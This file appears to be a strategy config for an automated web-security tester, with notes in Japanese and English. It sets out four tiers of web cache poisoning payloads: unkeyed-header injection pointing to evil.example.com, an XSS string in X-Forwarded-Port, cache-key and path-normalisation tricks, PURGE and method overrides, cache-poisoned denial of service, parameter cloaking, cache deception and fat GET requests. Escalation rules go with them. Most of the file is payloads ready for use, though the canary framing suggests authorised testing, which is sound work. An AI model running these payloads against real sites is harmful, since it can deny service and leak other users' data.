---
type: cache_poison
max_iterations: 4
---

# Cache Poisoning Refinement Strategy

## Tier 1: Canonical Unkeyed Headers

```
X-Forwarded-Host: evil.example.com.{CANARY}
X-Host: evil.example.com.{CANARY}
X-Forwarded-Server: evil.example.com.{CANARY}
X-HTTP-Host-Override: evil.example.com.{CANARY}
Forwarded: host=evil.example.com.{CANARY}
```

**成功条件**: oracle signal-a (poison reflected) AND signal-c (third party HIT)。
**次 tier トリガー**: poison response にも canary が現れない。

## Tier 2: Scheme / Port / Protocol Headers

```
X-Forwarded-Scheme: http
X-Forwarded-Proto: ftp
X-Forwarded-Port: 8080.{CANARY}
X-Forwarded-Ssl: off
X-Url-Scheme: nothttps

# Multiple combinations
X-Forwarded-Host: target.com
X-Forwarded-Port: 443"><script>alert('{CANARY}')</script>
```

**成功条件**: scheme/port mix で error page or canary が cache に。
**次 tier トリガー**: ヘッダ全種で reflect なし。

## Tier 3: Path / Method / Cache-key Manipulation

```
# Cache key buster + unkeyed header
GET /?cb={CANARY}
X-Forwarded-Host: evil.example.com

# Path normalization (cache key boundary attack)
GET /index.html
GET /index.html/..
GET /index.html;param={CANARY}
GET /index.html#fragment   (some caches key on this)
GET //index.html           (double slash)

# HTTP method override
X-HTTP-Method-Override: POST
X-HTTP-Method: PURGE       (cache purge ability check)
PURGE /                    (Varnish)
FASTLYPURGE /

# Vary exploitation
- 実 Vary が User-Agent → 同じ UA で poison + 別セッションで取得
```

**成功条件**: cache key を attacker が制御 → poison 確実に。
**次 tier トリガー**: 全 path で同一 cache key、normalization 不可。

## Tier 4: Multi-stage / Vary Bypass / DoS Variants

```
# DoS via 500 cache (CPDoS - Cache Poisoned DoS)
- HTTP method override で 405 を引き起こし cache させる
- Oversize header (X-Meta: AAA...x10000) で 400 を cache させる
- Cookie X-Forwarded-Host で internal-only path をエラーで cache

# Cache key normalization differential
- Front-end が大文字小文字無視、back-end が区別
  GET /AdMin?x=1  → cache key /admin?x=1
  → /admin の正規 response が attacker 制御に

# Param cloaking
GET /?utm_source=valid&utm_source=<canary>
- 一部 cache が最初の値、origin が最後の値を採用

# Cache deception
GET /api/me/profile.css        (本来 .css でない API を CSS として cache)
GET /admin;.png
- 静的アセットとして cache に残り、別ユーザに leak

# Fat GET (unkeyed body)
GET / HTTP/1.1
Content-Length: 200
<body bytes treated as part of next request>
```

**成功条件**: DoS (500 cached) or cache deception で別ユーザ data leak。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **header_keyed_in_cache (r1)** → Tier 3 (cache key manipulation)
- **cache_disabled_for_path (r2)** → 別 path に切り替えるか refute
- **cdn_strips_unkeyed_header (r3)** → Tier 2 (別 header 種別)
- **cache_window_too_short (i1)** → Tier 1 を rapid window で再試行 (max-age 制御)
- **cache_key_includes_query (i2)** → Tier 3 (query 共通化 + header poison)
- **regional_cache_isolation (i3)** → 同一 PoP の IP を `--resolve` で固定

## メモ

- `X-Cache`, `Age`, `X-Served-By`, `CF-Cache-Status`, `Fastly-Debug-*` をすべて記録
- third_party fetch は別 IP / 別 User-Agent / 別 cookie で行うこと (キャッシュ key 影響を排除)
- DoS-by-cache は production 影響あり → test path のみで実施
- Param Miner / Web Cache Vulnerability Scanner と組み合わせると payload 探索効率向上
